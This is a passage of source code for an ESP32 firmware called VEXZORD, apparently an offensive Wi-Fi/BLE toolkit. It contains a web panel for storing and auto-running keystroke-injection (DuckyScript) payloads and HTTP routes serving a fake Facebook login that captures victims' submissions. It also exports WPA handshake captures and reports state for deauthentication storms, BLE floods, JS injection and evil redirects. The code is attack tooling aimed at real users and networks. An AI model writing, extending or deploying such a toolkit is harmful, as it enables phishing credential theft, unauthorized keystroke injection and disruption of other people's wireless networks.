    "<textarea id=\"s\" spellcheck=\"false\" placeholder=\"REM your DuckyScript here\nDELAY 500\nGUI r\nDELAY 300\nSTRING notepad\nENTER\"></textarea>"
    "<div class=\"bar\">"
    "<button class=\"btn primary\" onclick=\"run()\">&#9654; Run</button>"
    "<button class=\"btn stop\" onclick=\"stop()\">&#9632; Stop</button>"
    "<label class=\"st\" style=\"margin-left:auto\"><input type=\"checkbox\" id=\"au\" onchange=\"setauto()\"> Auto-exec on start</label>"
    "</div>"
    "<p class=\"hint\" id=\"auh\">When on, the device runs the default payload automatically the moment the WiFi Duck starts (or a host is plugged in).</p>"
    "</div>"

    "<div class=\"card\">"
    "<div class=\"sec\">Saved payloads</div>"
    "<div class=\"row\">"
    "<select id=\"sel\"></select>"
    "<button class=\"btn primary\" onclick=\"runsaved()\">&#9654; Run</button>"
    "<button class=\"btn\" onclick=\"load()\">Load to editor</button>"
    "<button class=\"btn stop\" onclick=\"del()\">Delete</button>"
    "</div>"
    "<div class=\"row\" style=\"margin-top:10px\">"
    "<input id=\"nm\" placeholder=\"name (letters, digits, - _)\">"
    "<button class=\"btn\" onclick=\"save()\">&#128190; Save editor as...</button>"
    "</div>"
    "<p class=\"hint\">The last script you Run is also stored as <code>payload</code> (the default used by Auto-exec and the device's front button).</p>"
    "</div>"

    "<div class=\"card\">"
    "<div class=\"sec\">Payload library</div>"
    "<div class=\"row\" style=\"margin-bottom:10px\"><select id=\"cat\" onchange=\"renderlib()\"></select>"
    "<span class=\"hint\" style=\"margin:0\">Built-in demos &mdash; Load to edit, or Run directly.</span></div>"
    "<div id=\"lib\"></div>"
    "</div>"

    "<div class=\"card\">"
    "<div class=\"sec\">Import / Export</div>"
    "<div class=\"bar\">"
    "<a class=\"btn\" href=\"/duck/export\">&#11015;&#65039; Export all (.duck)</a>"
    "<button class=\"btn\" onclick=\"doimport()\">&#11014;&#65039; Import bundle</button>"
    "</div>"
    "<textarea id=\"imp\" style=\"min-height:90px;margin-top:10px\" spellcheck=\"false\" placeholder=\"Paste a .duck bundle here (sections like: === name ===) then press Import\"></textarea>"
    "<p class=\"hint\" id=\"imph\">Export downloads every saved payload as one file; Import restores them.</p>"
    "</div>"

    "<div class=\"card\">"
    "<div class=\"sec\">DuckyScript reference</div>"
    "<div class=\"grid\">"
    "<div><code class=\"k\">REM</code> <i>text</i> &mdash; comment</div><div><code class=\"k\">DELAY</code> <code>ms</code> &mdash; pause</div>"
    "<div><code class=\"k\">STRING</code> <code>text</code> &mdash; type text</div><div><code class=\"k\">STRINGLN</code> <code>text</code> &mdash; type + Enter</div>"
    "<div><code class=\"k\">DEFAULTDELAY</code> <code>ms</code> &mdash; gap between lines</div><div><code class=\"k\">REPEAT</code> <code>n</code> &mdash; repeat last line</div>"
    "<div><code class=\"k\">DELAY</code> <code>200-800</code> &mdash; random pause in range</div><div><code class=\"k\">DEFINE</code> <code>#NAME</code> <i>value</i> &mdash; constant</div>"
    "<div><code class=\"k\">VAR</code> <code>$x</code> = <i>value</i> &mdash; variable</div><div>Use <code>$x</code> / <code>#NAME</code> inside <code>STRING</code> &mdash; substituted</div>"
    "<div>Modifiers: <code>GUI</code>/<code>WINDOWS</code> <code>CTRL</code> <code>ALT</code> <code>SHIFT</code></div><div>Combos: <code>GUI r</code>, <code>CTRL ALT DELETE</code>, <code>CTRL SHIFT ESC</code></div>"
    "<div>Keys: <code>ENTER</code> <code>TAB</code> <code>ESC</code> <code>SPACE</code> <code>BACKSPACE</code> <code>DELETE</code></div><div>Nav: <code>UP</code> <code>DOWN</code> <code>LEFT</code> <code>RIGHT</code> <code>HOME</code> <code>END</code> <code>PAGEUP</code> <code>PAGEDOWN</code></div>"
    "<div>Function: <code>F1</code> .. <code>F12</code> <code>CAPSLOCK</code> <code>INSERT</code></div><div>Each line = keys pressed together, then released.</div>"
    "</div>"
    "<p class=\"hint\">Keyboard layout is <b>US (QWERTY)</b>. On a target set to another layout, some symbols/accented characters may differ.</p>"
    "<p class=\"hint\">On the device: <b>tap the side button</b> to cycle the armed saved payload, <b>front button</b> to fire it, <b>hold the side button</b> to exit.</p>"
    "</div>"

    "<script>"
    "var S=document.getElementById('s'),ST=document.getElementById('stat'),D=document.getElementById('dot'),AU=document.getElementById('au');"
    "var LIB=[];"
    "function post(u,b){return fetch(u,{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:b});}"
    "function enc(o){return Object.keys(o).map(k=>encodeURIComponent(k)+'='+encodeURIComponent(o[k])).join('&');}"
    "function run(){post('/duck/run',enc({script:S.value})).then(poll);}"
    "function stop(){fetch('/duck/stop').then(poll);}"
    "function runsaved(){var n=document.getElementById('sel').value;if(n)fetch('/duck/runsaved?name='+encodeURIComponent(n)).then(poll);}"
    "function save(){var n=document.getElementById('nm').value||'payload';post('/duck/save',enc({name:n,script:S.value})).then(()=>list());}"
    "function del(){var n=document.getElementById('sel').value;if(n)fetch('/duck/del?name='+encodeURIComponent(n)).then(()=>list());}"
    "function load(){var n=document.getElementById('sel').value;if(n)fetch('/duck/load?name='+encodeURIComponent(n)).then(r=>r.text()).then(t=>{S.value=t;});}"
    "function library(){fetch('/duck/library').then(r=>r.json()).then(a=>{LIB=a;var c=document.getElementById('cat'),cats=[];a.forEach(p=>{if(cats.indexOf(p.c)<0)cats.push(p.c);});c.innerHTML='';cats.forEach(x=>{var o=document.createElement('option');o.value=o.textContent=x;c.appendChild(o);});renderlib();});}"
    "function renderlib(){var c=document.getElementById('cat').value,box=document.getElementById('lib');box.innerHTML='';LIB.filter(p=>p.c===c).forEach(p=>{"
    "var d=document.createElement('div');d.className='row';d.style.border='1px solid var(--line)';d.style.borderRadius='9px';d.style.padding='9px 11px';d.style.marginBottom='8px';"
    "var info=document.createElement('div');info.style.flex='1';info.style.minWidth='160px';"
    "var nm=document.createElement('b');nm.textContent=p.n;var ds=document.createElement('div');ds.className='hint';ds.style.margin='2px 0 0';ds.textContent=p.d;info.appendChild(nm);info.appendChild(ds);"
    "var lb=document.createElement('button');lb.className='btn';lb.textContent='Load';lb.onclick=function(){S.value=p.s;window.scrollTo(0,0);};"
    "var rb=document.createElement('button');rb.className='btn primary';rb.textContent='\\u25B6 Run';rb.onclick=function(){S.value=p.s;run();};"
    "d.appendChild(info);d.appendChild(lb);d.appendChild(rb);box.appendChild(d);});}"
    "function doimport(){var b=document.getElementById('imp').value;if(!b)return;post('/duck/import',enc({bundle:b})).then(r=>r.json()).then(j=>{document.getElementById('imph').textContent='Imported '+j.count+' payload(s).';document.getElementById('imp').value='';list();});}"
    "function setauto(){fetch('/duck/autorun?on='+(AU.checked?'1':'0'));}"
    "function list(){fetch('/duck/list').then(r=>r.json()).then(a=>{var s=document.getElementById('sel');s.innerHTML='';a.forEach(n=>{var o=document.createElement('option');o.value=o.textContent=n;s.appendChild(o);});});}"
    "function poll(){fetch('/duck/status').then(r=>r.json()).then(j=>{ST.textContent=j.busy?('Running '+j.done+'/'+j.total):(j.hid?j.msg:'HID disabled');D.className='dot'+(j.busy?' run':'');AU.checked=j.autorun;});}"
    "list();library();setInterval(poll,1000);poll();"
    "</script>"
    "</div></body></html>";
}

// -------- WiFi Duck LCD screen (240x135, blood theme) --------

void drawDuckScreenStatus();  // fwd

void drawDuckScreen() {
  M5.Lcd.fillScreen(C_BG);
  fillVGrad(0, 0, 240, 26, C_HDR_TOP, C_HDR_BOT);
  M5.Lcd.setTextDatum(MC_DATUM);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(TFT_WHITE);
  M5.Lcd.drawString("WIFI DUCK", 112, 13);
  drawStatusDot(true);

  M5.Lcd.setTextDatum(TL_DATUM);
  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_MUTED, C_BG);   M5.Lcd.drawString("AP SSID", 8, 31);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(TFT_WHITE, C_BG); M5.Lcd.drawString(duckSsid, 8, 41);

  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_MUTED, C_BG);   M5.Lcd.drawString("Pass", 8, 61);
  M5.Lcd.setTextColor(TFT_WHITE, C_BG); M5.Lcd.drawString(duckPass, 44, 61);
  // Access: join the WPA2 AP above, then open the control panel at the gateway.
  M5.Lcd.setTextColor(C_MUTED, C_BG);   M5.Lcd.drawString("Panel", 8, 73);
  M5.Lcd.setTextColor(C_ACCENT2, C_BG); M5.Lcd.drawString("http://" + APIP.toString() + "/", 44, 73);
#if !DUCK_HID
  M5.Lcd.setTextColor(C_DANGER, C_BG);  M5.Lcd.drawString("HID OFF - rebuild USB-OTG", 8, 85);
#endif

  drawDuckScreenStatus();
  drawBloodFrame();
}

// Status card + live battery (redrawn each tick without a full repaint).
void drawDuckScreenStatus() {
  M5.Lcd.fillRoundRect(8, 97, 224, 31, 8, C_CARD);
  M5.Lcd.setTextDatum(TL_DATUM);
  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_MUTED, C_CARD);
  M5.Lcd.drawString("STATUS", 16, 103);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(duckBusy ? C_COUNT : C_OK, C_CARD);
  String st = duckBusy ? ("RUN " + String(duckLinesDone) + "/" + String(duckLinesTotal))
                       : duckStatusMsg;
  if (st.length() > 10) st = st.substring(0, 10);
  M5.Lcd.drawString(st, 16, 113);

  // Armed payload (what BtnA fires); BtnB taps cycle it.
  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextDatum(TR_DATUM);
  M5.Lcd.setTextColor(C_MUTED, C_CARD);
  M5.Lcd.drawString("ARMED " + String(duckArmedSlot + 1) + "/" + String(duckSlotCount), 224, 102);
  String an = (duckSlotCount > 0) ? duckSlotName[duckArmedSlot] : String("payload");
  if (an.length() > 13) an = an.substring(0, 12) + "~";
  M5.Lcd.setTextColor(C_ACCENT2, C_CARD);
  M5.Lcd.drawString(an, 224, 115);
  M5.Lcd.setTextDatum(TL_DATUM);

  drawBatteryAt(210, 38, C_MUTED, C_BG);   // keep the battery reading current
}

// Bring up the WiFi Duck AP (WPA2) + web control panel, and show its screen.
void startDuck() {
  activeProject = PROJ_DUCK;
  WiFi.mode(WIFI_AP);
  WiFi.softAPConfig(APIP, APIP, IPAddress(255, 255, 255, 0));
  WiFi.softAP(duckSsid.c_str(), duckPass.c_str());   // WPA2-protected
  dnsServer.start(DNS_PORT, "*", APIP);              // captive-style: any URL -> panel
  webServer.begin();
  duckUp = true;

  appState = ST_DUCK_RUNNING;
  duckBusy = false;
  duckStatusMsg = "Idle";
  duckLoadSlots();        // populate the on-device arming slots from saved payloads
  drawDuckScreen();
  lastTick = millis();

  // Auto-exec: fire the saved default payload as soon as the Duck comes up.
  if (duckAutorun) {
    String s = duckReadFile(DUCK_DEFAULT);
    if (s.length()) { duckStartScript(s); drawDuckScreenStatus(); }
  }
}

// Tear the WiFi Duck down and hand the web server back to the portal side.
void stopDuck() {
  if (duckUp) {
    dnsServer.stop();
    webServer.stop();
    WiFi.softAPdisconnect(true);
    WiFi.mode(WIFI_OFF);
    duckUp = false;
  }
  duckStop();
  if (duckBle) { bleKbdEnd(); duckBle = false; }
  activeProject = PROJ_PORTAL;
}

// Register HTTP routes once. Handlers are safe to attach before the AP is up;
// this runs a single time from setup() so repeated start/stop cycles don't
// ======================= OTA firmware update =======================

String otaPage(const char *msg = nullptr) {
  String css =
    ":root{--bg:#0d0708;--card:#1a1012;--line:#3a1c1e;--txt:#e9e2e2;--mut:#b09a9a;--accent:#c01818;--ok:#30a36c}"
    "*{box-sizing:border-box}body{margin:0;background:var(--bg);color:var(--txt);font-family:-apple-system,Segoe UI,Roboto,Helvetica,Arial,sans-serif;line-height:1.5}"
    ".top{background:linear-gradient(90deg,#3a0607,#b11212);padding:18px 20px;border-bottom:3px solid #6e0a0a}"
    ".top h1{margin:0;font-size:20px}.top p{margin:3px 0 0;color:#f0c9c9;font-size:13px}"
    ".wrap{max-width:680px;margin:0 auto;padding:16px}"
    ".card{background:var(--card);border:1px solid var(--line);border-radius:12px;padding:20px;margin:0 0 16px}"
    ".btn{display:inline-block;padding:10px 16px;border-radius:10px;border:1px solid var(--line);background:var(--card);color:var(--txt);text-decoration:none;font-size:15px;cursor:pointer}"
    ".btn.primary{background:var(--accent);border-color:var(--accent);color:#fff}"
    ".bar{display:flex;gap:10px;margin:16px 0 0}"
    ".msg{padding:10px 14px;border-radius:10px;margin:0 0 16px;font-size:14px}"
    ".ok{background:rgba(48,163,108,.15);border:1px solid var(--ok);color:#8ff0c4}"
    ".err{background:rgba(229,72,77,.15);border:1px solid #e5484d;color:#ff9a9d}"
    "label{display:block;color:var(--mut);font-size:12px;text-transform:uppercase;letter-spacing:.5px;margin:0 0 8px}"
    "input[type=file]{color:var(--txt);font-size:15px}"
    ".hint{color:var(--mut);font-size:12px;margin:8px 0 0}";
  String body =
    "<!DOCTYPE html><html lang=\"en\"><head><meta charset=\"UTF-8\">"
    "<meta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\">"
    "<title>" + attrEsc(cfgSsid) + " :: OTA Update</title><style>" + css + "</style></head><body>"
    "<div class=\"top\"><h1>&#11014;&#65039; OTA Update</h1><p>VEXZORD &middot; flash new firmware over Wi-Fi</p></div>"
    "<div class=\"wrap\">";
  if (msg) body += "<div class=\"msg " + String(Update.hasError() ? "err" : "ok") + "\">" + String(msg) + "</div>";
  body +=
    "<div class=\"card\">"
    "<form method=\"POST\" action=\"/ota\" enctype=\"multipart/form-data\">"
    "<label>Firmware .bin file</label>"
    "<input type=\"file\" name=\"firmware\" accept=\".bin\">"
    "<p class=\"hint\">Upload the compiled .bin (app image, ~1.5 MB). The device reboots automatically after a successful flash.</p>"
    "<div class=\"bar\"><button class=\"btn primary\" type=\"submit\">&#128640; Flash firmware</button>"
    "<a class=\"btn\" href=\"/admin\">Back</a></div>"
    "</form></div>"
    "</div></body></html>";
  return body;
}

// stack duplicate handlers.
void registerRoutes() {
  // Victim-facing: capture a submission (no auth).
  webServer.on("/post", []() {
    webServer.send(HTTP_CODE, "text/html", posted());  // addCapture() bumps the counters
    if (laughOn || twinActive) playLaugh();   // evil laugh on every capture (always in twin mode)
    else if (soundOn) M5.Speaker.tone(4000, 60);
    if (ledBlinkOn) startBlink();  // non-blocking; loop() redraws the dashboard
  });

  // Victim-facing: the Facebook login page (reused by the Instagram template's
  // "Entrar com o Facebook" button). Same capture path -- its form posts to /post.
  webServer.on("/facebook", []() {
    webServer.send(HTTP_CODE, "text/html", tplFacebook());
  });

  // Operator-facing: all gated behind the login when it is enabled.
  webServer.on("/admin", []() {
    if (!requireAuth()) return;
    webServer.send(HTTP_CODE, "text/html", dashboardPage());
  });
  webServer.on("/clear", []() {
    if (!requireAuth()) return;
    webServer.send(HTTP_CODE, "text/html", clear());
  });
  webServer.on("/export.csv", []() {
    if (!requireAuth()) return;
    sendCsvExport();   // streams the full history from flash
  });
  webServer.on("/export.json", []() {
    if (!requireAuth()) return;
    sendJsonExport();  // streams the full history from flash
  });
  webServer.on("/capture.pcap", []() {
    if (!requireAuth()) return;
    sendPcap();        // WPA handshake/PMKID capture (empty until Capture WPA runs)
  });
  webServer.on("/files", []() {
    if (!requireAuth()) return;
    webServer.send(HTTP_CODE, "text/html", filesPage());
  });
  webServer.on("/fs/get", []() {
    if (!requireAuth()) return;
    sendFileGet();
  });
  webServer.on("/fs/del", []() {
    if (!requireAuth()) return;
    String path = webServer.arg("path");
    if (path.length() && path[0] == '/') LittleFS.remove(path);
    webServer.sendHeader("Location", "/files");
    webServer.send(303, "text/plain", "");
  });
  // ---- OTA firmware update ----
  webServer.on("/ota", HTTP_GET, []() {
    if (!requireAuth()) return;
    webServer.send(HTTP_CODE, "text/html", otaPage());
  });
  webServer.on("/ota", HTTP_POST, []() {
    if (!requireAuth()) return;
    bool ok = !Update.hasError();
    webServer.send(HTTP_CODE, "text/html",
      otaPage(ok ? "Firmware flashed! Rebooting in 3 s&hellip;" : "Update failed &mdash; check the .bin file."));
    if (ok) { delay(3000); ESP.restart(); }
  }, []() {
    if (authOn && !webServer.authenticate(adminUser.c_str(), adminPass.c_str())) return;
    HTTPUpload &up = webServer.upload();
    if (up.status == UPLOAD_FILE_START) {
      Update.begin(UPDATE_SIZE_UNKNOWN);
    } else if (up.status == UPLOAD_FILE_WRITE) {
      Update.write(up.buf, up.currentSize);
    } else if (up.status == UPLOAD_FILE_END) {
      Update.end(true);
    }
  });

  webServer.on("/settings", HTTP_GET, []() {
    if (!requireAuth()) return;
    webServer.send(HTTP_CODE, "text/html", settingsPage(false));
  });
  webServer.on("/settings", HTTP_POST, []() {
    if (!requireAuth()) return;
    bool restartAp = applySettings();
    webServer.send(HTTP_CODE, "text/html", settingsPage(true));
    if (restartAp) {  // SSID changed -- reply is out, now cycle the AP
      delay(200);
      WiFi.softAPdisconnect(true);
      // Re-apply the gateway config: without this the AP reverts to the ESP32
      // default IP (192.168.4.1) and the 172.0.0.1 shown on screen / in the
      // pages stops working.
      WiFi.softAPConfig(APIP, APIP, IPAddress(255, 255, 255, 0));
      WiFi.softAP(cfgSsid.c_str());
    }
  });

  // ---- WiFi Duck control panel (operator-only; AP is WPA2-protected) ----
  webServer.on("/duck/run", HTTP_POST, []() {
    if (!requireAuth()) return;
    String s = webServer.arg("script");
    duckWriteFile(DUCK_DEFAULT, s);   // remember the last run as the default
    duckStartScript(s);
    if (appState == ST_DUCK_RUNNING) drawDuckScreenStatus();
    webServer.send(HTTP_CODE, "application/json", "{\"ok\":true}");
  });
  webServer.on("/duck/stop", []() {
    if (!requireAuth()) return;
    duckStop();
    webServer.send(HTTP_CODE, "application/json", "{\"ok\":true}");
  });
  webServer.on("/duck/save", HTTP_POST, []() {
    if (!requireAuth()) return;
    bool ok = duckWriteFile(duckPathFor(webServer.arg("name")), webServer.arg("script"));
    webServer.send(HTTP_CODE, "application/json", String("{\"ok\":") + (ok ? "true" : "false") + "}");
  });
  webServer.on("/duck/load", []() {
    if (!requireAuth()) return;
    webServer.send(HTTP_CODE, "text/plain", duckReadFile(duckPathFor(webServer.arg("name"))));
  });
  webServer.on("/duck/runsaved", []() {       // run a saved payload directly (no load)
    if (!requireAuth()) return;
    String s = duckReadFile(duckPathFor(webServer.arg("name")));
    if (s.length()) duckStartScript(s);
    if (appState == ST_DUCK_RUNNING) drawDuckScreenStatus();
    webServer.send(HTTP_CODE, "application/json", String("{\"ok\":") + (s.length() ? "true" : "false") + "}");
  });
  webServer.on("/duck/autorun", []() {         // toggle auto-exec on Duck start
    if (!requireAuth()) return;
    duckAutorun = (webServer.arg("on") == "1");
    saveSettings();
    webServer.send(HTTP_CODE, "application/json", String("{\"autorun\":") + (duckAutorun ? "true" : "false") + "}");
  });
  webServer.on("/duck/del", []() {
    if (!requireAuth()) return;
    LittleFS.remove(duckPathFor(webServer.arg("name")));
    webServer.send(HTTP_CODE, "application/json", "{\"ok\":true}");
  });
  webServer.on("/duck/list", []() {
    if (!requireAuth()) return;
    sendDuckList();
  });
  webServer.on("/duck/library", []() {        // built-in payload catalog
    if (!requireAuth()) return;
    sendDuckLibrary();
  });
  webServer.on("/duck/export", []() {         // download all saved payloads as a bundle
    if (!requireAuth()) return;
    sendDuckExport();
  });
  webServer.on("/duck/import", HTTP_POST, []() {  // restore payloads from a bundle
    if (!requireAuth()) return;
    int c = duckImportBundle(webServer.arg("bundle"));
    webServer.send(HTTP_CODE, "application/json", String("{\"ok\":true,\"count\":") + c + "}");
  });
  webServer.on("/duck/status", []() {
    if (!requireAuth()) return;
    webServer.send(HTTP_CODE, "application/json",
      String("{\"busy\":") + (duckBusy ? "true" : "false") +
      ",\"done\":"  + String(duckLinesDone) +
      ",\"total\":" + String(duckLinesTotal) +
      ",\"hid\":"   + String(DUCK_HID ? "true" : "false") +
      ",\"autorun\":" + String(duckAutorun ? "true" : "false") +
      ",\"msg\":"   + jsonStr(duckStatusMsg) + "}");
  });

  webServer.on("/api/status", []() {
    if (!requireAuth()) return;
    String j = "{";
    j += "\"bat\":" + String(getBatteryPct());
    j += ",\"heap\":" + String(ESP.getFreeHeap());
    j += ",\"heap_min\":" + String(ESP.getMinFreeHeap());
    j += ",\"psram_free\":" + String((unsigned long)ESP.getFreePsram());
    j += ",\"psram_total\":" + String((unsigned long)ESP.getPsramSize());
    j += ",\"ambient_on\":" + String(ambientOn ? "true" : "false");
    j += ",\"ambient_playing\":" + String(ambientPlaying() ? "true" : "false");
    j += ",\"up\":" + String(millis() / 1000);
    j += ",\"flash_used\":" + String((unsigned long)LittleFS.usedBytes());
    j += ",\"flash_total\":" + String((unsigned long)LittleFS.totalBytes());
    j += ",\"captures\":" + String(capcount);
    j += ",\"stored\":" + String(storedCount);
    j += ",\"unique\":" + String(uniqueEmails());
    j += ",\"clients\":" + String(WiFi.softAPgetStationNum());
    j += ",\"ssid\":" + jsonStr(cfgSsid);
    j += ",\"ch\":" + String(WiFi.channel());
    j += ",\"mac\":\"" + WiFi.softAPmacAddress() + "\"";
    j += ",\"portal\":" + String(portalStarted ? "true" : "false");
    j += ",\"twin\":" + String(twinActive ? "true" : "false");
    j += ",\"duck\":" + String(duckUp ? "true" : "false");
    j += ",\"duck_busy\":" + String(duckBusy ? "true" : "false");
    j += ",\"spam\":" + String(spamActive ? "true" : "false");
    j += ",\"spam_count\":" + String(spamCount);
    j += ",\"spam_mode\":" + String((int)spamMode);
    j += ",\"clone\":" + String(cloneAdvertising ? "true" : "false");
    j += ",\"clone_name\":" + jsonStr(cloneProfile.valid ? cloneProfile.name : "");
    j += ",\"net_devs\":" + String(netDevCount);
    j += ",\"mac_rand\":" + String(macRandomize ? "true" : "false");
    j += ",\"sta\":" + String(staConnected ? "true" : "false");
    j += ",\"webhook\":" + String(webhookOn ? "true" : "false");
    j += ",\"ble_count\":" + String(bleCount);
    j += ",\"pkt_total\":" + String(pktTotal);
    j += ",\"deauth_total\":" + String(deauthTotal);
    j += ",\"sta_sniff\":" + String(staCount);
    j += ",\"ssdp_count\":" + String(ssdpCount);
    j += ",\"dns_count\":" + String(dnsLogCount);
    j += ",\"dns_on\":" + String(dnsLogOn ? "true" : "false");
    j += ",\"pwna_count\":" + String(pwnaCount);
    j += ",\"epoch\":" + String(skullEpoch());
    j += ",\"epoch_pct\":" + String(skullEpochPct());
    j += ",\"activity\":" + String(skullActivityScore());
    j += ",\"skull_mood\":" + jsonStr(skullMoodName());
    j += ",\"life_sessions\":" + String(skullLifeSessions);
    j += ",\"life_epochs_completed\":" + String(skullLifeEpochs);
    j += ",\"life_best_activity\":" + String(skullLifeBest);
    j += ",\"life_hunting_sec\":" + String(skullLifeHuntingSec);
    j += ",\"life_bored_sec\":" + String(skullLifeBoredSec);
    j += ",\"session_captures\":" + String(skullSessionCaptures());
    j += ",\"pscan_busy\":" + String(pscanBusy ? "true" : "false");
    j += ",\"ir_saved\":" + String(irSavedCount());
    j += ",\"ble_trackers\":" + String(bleTrackerCount());
    j += ",\"ble_last_scan_age\":" + String(bleLastScanAgeSec());
    j += ",\"events\":" + String(evCount);
    j += ",\"auth_flood\":" + String(appState == ST_AUTH_FLOOD ? "true" : "false");
    j += ",\"auth_flood_sent\":" + String(authFloodSent);
    j += ",\"deauth_storm\":" + String(appState == ST_DEAUTH_STORM ? "true" : "false");
    j += ",\"storm_sent\":" + String(stormSent);
    j += ",\"csa_attack\":" + String(appState == ST_CSA_ATTACK ? "true" : "false");
    j += ",\"csa_sent\":" + String(csaSent);
    j += ",\"ssid_fuzz\":" + String(appState == ST_SSID_FUZZ ? "true" : "false");
    j += ",\"fuzz_sent\":" + String(fuzzSent);
    j += ",\"espnow_flood\":" + String(appState == ST_ESPNOW_FLOOD ? "true" : "false");
    j += ",\"espnow_sent\":" + String(espnowSent);
    j += ",\"ble_flood\":" + String(appState == ST_BLE_FLOOD ? "true" : "false");
    j += ",\"ble_flood_sent\":" + String(bleFloodSent);
    j += ",\"sour_apple\":" + String(appState == ST_BLE_SOUR ? "true" : "false");
    j += ",\"sour_sent\":" + String(sourSent);
    j += ",\"ble_detect\":" + String(appState == ST_BLE_DETECT ? "true" : "false");
    j += ",\"detect_alerts\":" + String(detectAlerts);
    j += ",\"ble_fuzz\":" + String(appState == ST_BLE_FUZZ ? "true" : "false");
    j += ",\"ble_fuzz_sent\":" + String(bleFuzzSent);
    j += ",\"smart_portal\":" + String(smartPortal ? "true" : "false");
    j += ",\"js_inject\":" + String(jsInject ? "true" : "false");
    j += ",\"evil_redirect\":" + String(evilRedirect ? "true" : "false");
    j += ",\"redirect_url\":" + jsonStr(redirectUrl);
    j += ",\"http_log_count\":" + String(httpLogCount);
    j += "}";
    webServer.send(HTTP_CODE, "application/json", j);
  });

  // Ambient soundtrack toggle from the dashboard (operator-only).
  webServer.on("/api/ambient", HTTP_POST, []() {
    if (!requireAuth()) return;
    ambientOn = (webServer.arg("on") == "1");
    if (!ambientOn) ambientStop();
    saveSettings();
    logEvent(EV_AMBIENT, ambientOn ? "soundtrack on" : "soundtrack off");
    webServer.send(HTTP_CODE, "application/json",
      String("{\"ok\":true,\"ambient_on\":") + (ambientOn ? "true" : "false") + "}");
  });

  // Event timeline (operator-only): this boot's observed moments, newest
  // first, plus per-minute activity buckets for the last 15 minutes.
  webServer.on("/api/events.json", []() {
    if (!requireAuth()) return;
    unsigned long nowSec = millis() / 1000;
    int buckets[15] = {0};
    for (int i = 0; i < evCount; i++) {
      unsigned long t = vexEvents[i].ts / 1000;
      unsigned long ageMin = (nowSec >= t) ? (nowSec - t) / 60 : 0;
      if (ageMin < 15) buckets[14 - ageMin]++;
    }
    String j = "{\"ok\":true,\"count\":" + String(evCount);
    j += ",\"uptime_sec\":" + String(nowSec);
    j += ",\"events\":[";
    for (int i = 0; i < evCount; i++) {
      const VexEvent &e = vexEvents[evIdx(i)];
      if (i) j += ",";
      j += "{\"t\":" + String(e.ts / 1000) + ",\"type\":\"" + evTypeName(e.type) +
           "\",\"detail\":" + jsonStr(String(e.detail)) + "}";
    }
    j += "],\"activity_min\":[";
    for (int b = 0; b < 15; b++) {
      if (b) j += ",";
      j += String(buckets[b]);
    }
    j += "]}";
    webServer.send(HTTP_CODE, "application/json", j);
  });

  // Same timeline as a downloadable CSV (uptime seconds, type, detail),
  // oldest first so it reads chronologically in a spreadsheet.
  webServer.on("/api/events.csv", []() {
    if (!requireAuth()) return;
    String c = "uptime_sec,type,detail\r\n";
    for (int i = evCount - 1; i >= 0; i--) {
      const VexEvent &e = vexEvents[evIdx(i)];
      String det = String(e.detail);
      det.replace(",", ";");  // keep the CSV to 3 honest columns
      c += String(e.ts / 1000) + "," + evTypeName(e.type) + "," + det + "\r\n";
    }
    webServer.sendHeader("Content-Disposition",
                         "attachment; filename=vexzord-events.csv");
    webServer.send(HTTP_CODE, "text/csv", c);
  });

  // Skull life statistics export: lifetime sessions/epochs, best hunger,
  // hunting vs. bored time and souls, as a downloadable JSON.
  webServer.on("/api/skull-life.json", []() {
    if (!requireAuth()) return;
    skullLifeTick();
    String j = "{";
    j += "\"mood\":" + jsonStr(skullMoodName());
    j += ",\"phrase\":" + jsonStr(skullMoodPhrase());
    j += ",\"activity\":" + String(skullActivityScore());
    j += ",\"session_sec\":" + String(millis() / 1000);
    j += ",\"epoch_current\":" + String(skullEpoch());
    j += ",\"epoch_pct\":" + String(skullEpochPct());
    j += ",\"life_sessions\":" + String(skullLifeSessions);
    j += ",\"life_epochs_completed\":" + String(skullLifeEpochs);
    j += ",\"life_best_activity\":" + String(skullLifeBest);
    j += ",\"life_hunting_sec\":" + String(skullLifeHuntingSec);
    j += ",\"life_bored_sec\":" + String(skullLifeBoredSec);
    j += ",\"souls_lifetime\":" + String(capcount);
    j += ",\"souls_session\":" + String(skullSessionCaptures());
    j += ",\"observed\":{\"ble\":" + String(bleCount);
    j += ",\"lan\":" + String(netDevCount);
    j += ",\"sta\":" + String(staCount);
    j += ",\"pwnagotchis\":" + String(pwnaCount) + "}";
    j += "}";
    webServer.sendHeader("Content-Disposition",
                         "attachment; filename=vexzord-skull-life.json");
    webServer.send(HTTP_CODE, "application/json", j);
  });

  webServer.on("/api/netscan", []() {
    if (!requireAuth()) return;
    if (WiFi.status() != WL_CONNECTED) {
      webServer.send(HTTP_CODE, "application/json", "{\"ok\":false,\"err\":\"No STA uplink\"}");
      return;
    }
    netScanRun();
    String j = "{\"ok\":true,\"count\":" + String(netDevCount);
    // Network context of the STA uplink (own IP, gateway, mask, DNS,
    // SSID): labels the inventory with the network it was taken from.
    j += ",\"ctx\":{\"ip\":\"" + WiFi.localIP().toString() +
         "\",\"gw\":\"" + WiFi.gatewayIP().toString() +
         "\",\"mask\":\"" + WiFi.subnetMask().toString() +
         "\",\"dns\":\"" + WiFi.dnsIP().toString() +
         "\",\"ssid\":" + jsonStr(WiFi.SSID()) + "}";
    j += ",\"devs\":[";
    for (int i = 0; i < netDevCount; i++) {
      if (i) j += ",";
      uint8_t *b = (uint8_t *)&netDevs[i].ip;
      char ip[16]; snprintf(ip, sizeof(ip), "%d.%d.%d.%d", b[0], b[1], b[2], b[3]);
      char mac[18]; snprintf(mac, sizeof(mac), "%02X:%02X:%02X:%02X:%02X:%02X",
        netDevs[i].mac[0], netDevs[i].mac[1], netDevs[i].mac[2],
        netDevs[i].mac[3], netDevs[i].mac[4], netDevs[i].mac[5]);
      j += "{\"ip\":\"" + String(ip) + "\",\"mac\":\"" + String(mac) + "\",\"vendor\":\"" + String(ouiLookup(netDevs[i].mac)) + "\"}";
    }
    j += "]}";
    webServer.send(HTTP_CODE, "application/json", j);
  });

  // Wi-Fi survey: per-channel congestion (1-13) from the last on-device scan
  // (scanNetworks). Heuristic, labelled as such: each AP contributes linear
  // power 10^(rssi/10); a channel's score sums APs up to 4 channels away,
